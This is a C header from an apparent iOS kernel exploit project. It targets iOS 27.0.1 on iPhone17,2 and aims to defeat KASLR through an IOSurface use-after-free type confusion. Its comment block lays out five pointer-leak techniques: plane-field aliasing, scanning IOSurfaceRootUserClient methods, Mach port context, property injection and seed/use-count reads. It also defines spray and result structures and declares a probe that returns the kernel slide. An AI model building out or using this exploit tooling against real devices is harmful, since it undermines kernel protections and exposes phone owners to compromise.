#ifndef UAF_TYPE_CONFUSION_H
#define UAF_TYPE_CONFUSION_H

#include <stdint.h>
#include <stdbool.h>

// ============================================================
//  KASLR Defeat via IOSurface UAF Type Confusion
//  Target: iOS 27.0.1 / iPhone17,2 (A18 Pro)
//
//  Strategy:
//  After IOSurface UAF → spray reclaim, the stale handle points
//  to a valid IOSurface in the same type-isolated zone. Direct
//  field reads (width/height/allocsize) return the NEW surface's
//  user-visible fields — no kernel pointers there.
//
//  This probe attacks from three angles:
//
//  A. FIELD ALIASING:
//     IOSurface plane accessors read from deeper kernel object
//     offsets (0x80+ for planeInfo). If we create a spray surface
//     with unusual plane configurations, these accessors may read
//     from offsets that alias with adjacent kernel metadata in
//     a different allocation context.
//
//  B. IOKIT EXTERNAL METHOD SCAN:
//     IOSurfaceRootUserClient exposes ~40 external methods.
//     Some (e.g., get_ycbcr_matrix, bulk_lookup, increment_use_count)
//     may return internal kernel data. We enumerate all selectors
//     and scan outputs for kernel pointers.
//
//  C. MACH PORT CONTEXT:
//     After IOSurfaceLookup on the stale ID, the returned proxy
//     holds a Mach port. mach_port_get_context() on IOKit ports
//     sometimes stores the kernel object address as context.
//
//  D. IOSurface PROPERTY INJECTION:
//     Set a property on the stale surface via IOSurfaceSetValue,
//     then read it back. If the kernel uses a different codepath
//     for the reclaimed object, the property dict lookup might
//     traverse corrupt metadata and leak a kernel pointer.
//
//  E. IOSURFACE SEED / USE COUNT LEAK:
//     IOSurfaceGetSeed() / IOSurfaceGetUseCount() / GetPropertyMaximum()
//     read from kernel object fields. After reclaim, if these offsets
//     overlap with pointers from the new object's initialization,
//     they may contain kernel heap addresses.
// ============================================================

#define UAF_TC_LOG_SIZE     16384
#define UAF_TC_SPRAY_COUNT  512
#define UAF_TC_MAX_LEAKS    16

typedef struct {
    uint64_t value;
    char     source[64];
    uint8_t  confidence;  // 0=definite, 1=probable, 2=heuristic
} uaf_tc_leak_t;

typedef struct {
    bool     kaslr_defeated;
    uint64_t kernel_slide;
    uint64_t kernel_base;
    uint64_t leaked_ptr;
    char     source[64];

    int      probes_run;
    int      leaks_found;
    uaf_tc_leak_t leaks[UAF_TC_MAX_LEAKS];

    bool     type_confusion_possible;
    bool     iokit_method_leak;
    bool     port_context_leak;

    int      logbuf_len;
    char     logbuf[UAF_TC_LOG_SIZE];
} uaf_tc_result_t;

// Main entry: run all UAF type confusion KASLR probes.
// Returns kernel slide, or 0 on failure.
uint64_t kaslr_probe_uaf_confusion(uaf_tc_result_t *result);

#endif
